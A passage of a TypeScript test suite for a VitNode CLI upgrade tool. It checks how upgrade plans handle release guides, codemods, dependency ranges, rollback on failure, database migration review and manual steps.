    await savePlan();
    const { code, data } = await verify();

    expect(code).toBe(1);
    expect(statuses(data)).toMatchObject({
      appBuilds: "blocked",
      versions: "failed",
    });
    expect(ran).toEqual([]);
  });

  it("runs only with the CLI of the upgraded project", async () => {
    await upgraded();

    expect((await verify(undefined, {}, OLD)).error).toBe(
      "upgrade.cli_mismatch",
    );
  });

  it("reports migrations apart from the checks, and reads the database only when asked", async () => {
    write(
      "drizzle.config.ts",
      "export default defineVitNodeDrizzleConfig({});\n",
    );
    await upgraded();
    expect((await verify()).data).toMatchObject({
      migrations: { status: "notGenerated" },
    });
    mkdirSync(join(root, "migrations/20260102_upgrade"), { recursive: true });
    const { code, data } = await verify(undefined, { database: true });

    expect(code).toBe(0);
    expect(data).toMatchObject({
      migrations: { added: ["20260102_upgrade"], status: "needsReview" },
      verified: true,
    });
    expect(ran.filter(line => line.includes(" db "))).toEqual([
      expect.stringContaining("db status --json"),
    ]);

    const behind = await verify(
      createWorld({ pendingMigrations: ["20260102_upgrade"] }),
      { database: true },
    );
    expect(behind.code).toBe(1);
    expect(behind.errors).toEqual(["upgrade.database_failed"]);
  });
});

describe("upgrade guides", () => {
  const change = (id: string, rest: Record<string, unknown> = {}) => ({
    description: "What changed.",
    id,
    packages: ["@vitnode/api"],
    release: LATEST,
    steps: [{ text: `Step of ${id}.`, when: "after" }],
    title: `Change ${id}`,
    url: "https://vitnode.com/docs/guide",
    ...rest,
  });
  const CLEANUP = change("cleanup", {
    codemod: "i18n-check-script",
    optional: true,
    release: "2.0.0-canary.0",
    steps: [],
  });
  /** By default everything between the versions of these tests is reviewed. */
  const guided = (
    changes: Record<string, unknown>[],
    reviewed: Record<string, string>[] = [{ from: OLD, to: LATEST }],
    world: Partial<World> = {},
  ): World => {
    const result = parseUpgradeGuides({ changes, reviewed, schemaVersion: 1 });
    if (!result.ok) throw new Error(result.error);

    return createWorld({
      guides: { guides: result.guides, status: "ok" },
      ...world,
    });
  };
  const setScripts = (scripts: Record<string, string>) => {
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.scripts = scripts;
    });
  };
  /** Rewrites a word in a script, with a name of its own. */
  const wordCodemod = (id: string, from: string, to: string): Codemod => ({
    confirm: async () => Promise.resolve(null),
    files: () => ["package.json"],
    id,
    leftAlone: () => [],
    rewrite: (_, source) => source.replaceAll(from, to),
    targets: "*",
  });
  const codes = (issues: UpgradePlan["blockers"]) =>
    issues.map(({ code }) => code);

  it("needs no review when every release is covered and asks for nothing", async () => {
    const world = guided([]);
    const { plan } = await savePlan(world);

    expect(plan.guides).toMatchObject({ changes: [], gaps: [], status: "ok" });
    expect(plan.reviews).toEqual([]);
    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", yes: true },
          world,
        )
      ).code,
    ).toBe(0);
  });

  it("names the releases nobody reviewed", async () => {
    const world = guided([], [{ from: OLD, to: NEXT }]);
    const { plan } = await savePlan(world);

    expect(plan.reviews).toMatchObject([
      { code: "upgrade.release_notes", details: [`${NEXT} to ${LATEST}`] },
    ]);
    const before = snapshot();
    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", yes: true },
          world,
        )
      ).error,
    ).toBe("upgrade.review_required");
    expect(snapshot()).toEqual(before);
  });

  it("orders the steps of every release in between and lists each once", async () => {
    const { plan } = await planned(
      {},
      guided([
        change("b-last", { after: ["z-first"] }),
        change("z-first"),
        change("a-middle", { release: NEXT }),
        change("too-old", { release: OLD }),
        change("not-used", { packages: ["@vitnode/blog"] }),
        change("other-source", { appliesFrom: "<2.0.0-canary.1" }),
        change("other-target", { appliesTo: ">2.0.0-canary.3" }),
      ]),
    );

    expect(plan.guides.changes.map(({ id }) => id)).toEqual([
      "a-middle",
      "z-first",
      "b-last",
    ]);
    expect(codes(plan.reviews)).toEqual(Array(3).fill("upgrade.manual_step"));
    const steps = plan.steps.map(({ id }) => id);
    expect(steps.indexOf("a-middle.after.1")).toBeGreaterThan(
      steps.indexOf("install"),
    );
  });

  it("shows a code change in the plan, applies it and has nothing left", async () => {
    setScripts({
      "i18n:check": "vitnode i18n:check",
      lint: "vitnode i18n:check && oxlint",
    });
    const world = guided([CLEANUP]);
    const original = read("package.json");
    const { plan } = await savePlan(world);

    expect(plan.guides.edits).toEqual([
      {
        diff: expect.arrayContaining([
          '-    "i18n:check": "vitnode i18n:check",',
          '+    "i18n:check": "vitnode i18n check",',
        ]) as string[],
        path: "package.json",
      },
    ]);
    expect(plan.warnings).toContainEqual(
      expect.objectContaining({
        code: "upgrade.codemod_unsure",
        details: [expect.stringContaining('"lint"')],
      }),
    );
    expect(read("package.json")).toBe(original);

    const { code } = await run(
      runUpgradeApplyCommand,
      { plan: "plan.json", yes: true },
      world,
    );
    expect(code).toBe(0);
    expect(read("package.json")).toBe(
      original
        .replace('": "vitnode i18n:check",', '": "vitnode i18n check",')
        .replace(`^${OLD}`, `^${LATEST}`),
    );

    const checked = await run(
      runUpgradeVerifyCommand,
      { plan: "plan.json" },
      world,
      { version: LATEST },
    );
    expect(checked.data).toMatchObject({
      checks: expect.arrayContaining([
        expect.objectContaining({ id: "codemods", status: "passed" }),
      ]) as unknown,
    });
    const again = await planned({}, world);
    expect(again.plan.status).toBe("upToDate");
    expect(again.plan.guides.edits).toEqual([]);
  });

  it("leaves out a cleanup the project already has", async () => {
    setScripts({ "i18n:check": "vitnode i18n check" });
    const { plan } = await planned({}, guided([CLEANUP]));

    expect(plan.guides.changes).toEqual([]);
  });

  it("undoes everything when the installed CLI lacks the new command", async () => {
    setScripts({ "i18n:check": "vitnode i18n:check" });
    const world = guided([CLEANUP], undefined, {
      results: { "i18n check --help": 1 },
    });
    await savePlan(world);
    const before = read("package.json");

    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", yes: true },
          world,
        )
      ).error,
    ).toBe("upgrade.codemod_unconfirmed");
    expect(read("package.json")).toBe(before);
  });

  it("puts a code change back when the install fails", async () => {
    setScripts({ "i18n:check": "vitnode i18n:check" });
    const world = guided([CLEANUP], undefined, { install: () => 1 });
    const { plan } = await savePlan(world);
    const before = read("package.json");
    expect(plan.guides.edits).toHaveLength(1);

    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", yes: true },
          world,
        )
      ).error,
    ).toBe("upgrade.install_failed");
    expect(read("package.json")).toBe(before);
  });

  it.each([
    [">=19.0.0", ["upgrade.package_required"]],
    ["^19.1.0", []],
  ])(
    "holds everything a new peer range allows to a guide: %s",
    async (peer, expected) => {
      editJson<{ dependencies: Record<string, string> }>(
        "package.json",
        manifest => {
          manifest.dependencies.react = "^18.0.0";
        },
      );
      installPackage("react", "18.0.0");
      const { errors } = await planned(
        {},
        guided(
          [change("a", { requires: { packages: { react: "^19.0.0" } } })],
          undefined,
          {
            registry: {
              "@vitnode/api": {
                [LATEST]: release({}, { peerDependencies: { react: peer } }),
                [OLD]: release(),
              },
            },
          },
        ),
      );

      expect(errors).toEqual(expected);
    },
  );

  it("finds what a plugin without an app has installed", async () => {
    rmSync(join(root, "src"), { force: true, recursive: true });
    write("src/config.tsx", "export const notes = () => buildPlugin({});\n");
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.dependencies = {
        "@vitnode/api": OLD,
        "@vitnode/core": OLD,
        react: "^19.0.0",
      };
    });
    installPackage("@vitnode/core", OLD);
    installPackage("react", "19.2.0");
    const { errors, plan } = await planned(
      {},
      guided(
        [change("a", { requires: { packages: { react: "^19.1.0" } } })],
        undefined,
        {
          registry: {
            "@vitnode/api": { [LATEST]: release(), [OLD]: release() },
            "@vitnode/core": { [LATEST]: release(), [OLD]: release() },
          },
        },
      ),
    );

    expect(plan.project.mode).toBeNull();
    expect(errors).toEqual([]);
  });

  it("holds a local plugin's own copy to a guide", async () => {
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.workspaces = ["plugins/*"];
    });
    installPackage("react", "19.2.0");
    write(
      "plugins/notes/package.json",
      JSON.stringify({
        dependencies: { "@vitnode/api": OLD, react: "19.0.0" },
        name: "notes",
      }),
    );
    write("plugins/notes/src/config.api.ts", "export {};\n");
    write(
      "plugins/notes/node_modules/react/package.json",
      '{ "version": "19.0.0" }',
    );

    expect(
      (
        await planned(
          {},
          guided([
            change("a", { requires: { packages: { react: "^19.1.0" } } }),
          ]),
        )
      ).errors,
    ).toEqual(["upgrade.package_required"]);
  });

  it("holds an app whose copy stays to a guide", async () => {
    const app = (name: string, dependencies: Record<string, string>) => {
      write(
        `apps/${name}/package.json`,
        JSON.stringify({ dependencies, name }),
      );
      write(
        `apps/${name}/src/vitnode${name === "api" ? ".api" : ""}.config.ts`,
        name === "api"
          ? "export const vitNodeApiConfig = buildApiConfig({ plugins: [] });\n"
          : "export const vitNodeConfig = buildConfig({ plugins: [] });\n",
      );
    };
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.dependencies = {};
      manifest.workspaces = ["apps/*"];
    });
    rmSync(join(root, "src"), { force: true, recursive: true });
    app("api", { "@vitnode/api": OLD, react: "^18.0.0" });
    app("web", { react: "^19.0.0" });
    write("apps/web/vite.config.ts", "export default {};\n");
    write(
      "apps/api/node_modules/react/package.json",
      '{ "version": "18.0.0" }',
    );
    write(
      "apps/web/node_modules/react/package.json",
      '{ "version": "19.0.0" }',
    );
    const { errors, plan } = await planned(
      {},
      guided(
        [change("a", { requires: { packages: { react: "^19.1.0" } } })],
        undefined,
        {
          registry: {
            "@vitnode/api": {
              [LATEST]: release({}, { peerDependencies: { react: "^19.1.0" } }),
              [OLD]: release(),
            },
          },
        },
      ),
    );

    expect(
      plan.operations.filter(({ id }) => id === "react").map(edit => edit.path),
    ).toEqual(["apps/api/package.json"]);
    expect(errors).toEqual(["upgrade.package_required"]);
  });

  it.each<[string, () => World, string]>([
    [
      "a required code change this CLI doesn't have",
      () => guided([change("a", { codemod: "from-the-future" })]),
      "upgrade.codemod_unknown",
    ],
    [
      "a guide in a newer format",
      () => createWorld({ guides: { detail: "2", status: "unsupported" } }),
      "upgrade.guides_unsupported",
    ],
    [
      "a Node.js version the change can't use",
      () => guided([change("a", { requires: { node: ">=26" } })]),
      "upgrade.node_unsupported",
    ],
    [
      "a package that is missing",
      () =>
        guided([change("a", { requires: { packages: { react: ">=20" } } })]),
      "upgrade.package_required",
    ],
    [
      "code changes that undo each other",
      () =>
        guided(
          [
            change("a", { codemod: "one" }),
            change("b", { after: ["a"], codemod: "two" }),
          ],
          undefined,
          {
            codemods: [
              wordCodemod("one", "vitnode dev", "vitnode serve"),
              wordCodemod("two", "vitnode serve", "vitnode dev"),
            ],
          },
        ),
      "upgrade.codemod_conflict",
    ],
    [
      "a code change and a version change on one line",
      () =>
        guided([change("a", { codemod: "one" })], undefined, {
          codemods: [wordCodemod("one", `^${OLD}`, "workspace:*")],
        }),
      "upgrade.steps_conflict",
    ],
  ])("blocks on %s and writes nothing", async (_, world, code) => {
    const { plan } = await savePlan(world());
    const before = snapshot();

    expect(codes(plan.blockers)).toContain(code);
    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", reviewed: plan.planId, yes: true },
          world(),
        )
      ).error,
    ).toBe("upgrade.plan_blocked");
    expect(snapshot()).toEqual(before);
  });

  it("offers a code change only for the targets it was reviewed for", async () => {
    setScripts({ "i18n:check": "vitnode i18n:check" });
    const { plan } = await planned(
      {},
      guided([CLEANUP], undefined, { codemods: CODEMODS }),
    );

    expect(plan.guides.edits).toEqual([]);
  });

  it("goes on without an optional cleanup it doesn't have", async () => {
    const { plan } = await planned(
      {},
      guided([change("a", { codemod: "nope", optional: true, steps: [] })]),
    );

    expect(plan.status).toBe("available");
    expect(codes(plan.warnings)).toContain("upgrade.codemod_unknown");
  });

  it("refuses a plan when a guide changed after the review", async () => {
    const { plan } = await savePlan(guided([change("a")]));
    const before = snapshot();

    expect(
      (
        await run(
          runUpgradeApplyCommand,
          { plan: "plan.json", reviewed: plan.planId, yes: true },
          guided([change("a"), change("b")]),
        )
      ).error,
    ).toBe("upgrade.plan_stale");
    expect(snapshot()).toEqual(before);
  });

  it("asks for a database review only where there is a database", async () => {
    const world = guided([change("a", { database: "destructive" })]);
    expect(codes((await planned({}, world)).plan.reviews)).not.toContain(
      "upgrade.database_change",
    );

    write("drizzle.config.ts", "export default {};\n");
    expect(codes((await planned({}, world)).plan.reviews)).toContain(
      "upgrade.database_change",
    );
  });

  it("asks a person to read the notes of another publisher's plugin", async () => {
    useThirdParty("1.0.0", THIRD_PARTY_FEED);
    const { plan } = await planned(
      {},
      guided([], undefined, {
        packages: {
          [THIRD_PARTY]: {
            channels: { stable: "1.1.0" },
            releases: { "1.0.0": {}, "1.1.0": { requiresCore: "*" } },
          },
        },
        registry: {
          ...createWorld().registry,
          [THIRD_PARTY]: { "1.0.0": release(), "1.1.0": release() },
        },
      }),
    );

    expect(plan.reviews).toMatchObject([
      {
        code: "upgrade.plugin_release_notes",
        details: [`${THIRD_PARTY}: 1.0.0 to 1.1.0`],
      },
    ]);
  });

  it("lists manual steps after the checks instead of passing them", async () => {
    const world = guided([change("a")]);
    const { plan } = await savePlan(world);
    const { data } = await run(
      runUpgradeApplyCommand,
      { plan: "plan.json", reviewed: plan.planId, yes: true },
      world,
    );
    expect(data).toMatchObject({
      manualTasks: [
        { code: "upgrade.guide.a", nextStep: "https://vitnode.com/docs/guide" },
        { code: "upgrade.verify" },
      ],
    });

    const verified = await run(
      runUpgradeVerifyCommand,
      { plan: "plan.json" },
      world,
      { version: LATEST },
    );
    expect(verified.data).toMatchObject({
      manualSteps: [{ id: "a", text: "Step of a." }],
    });
  });
});
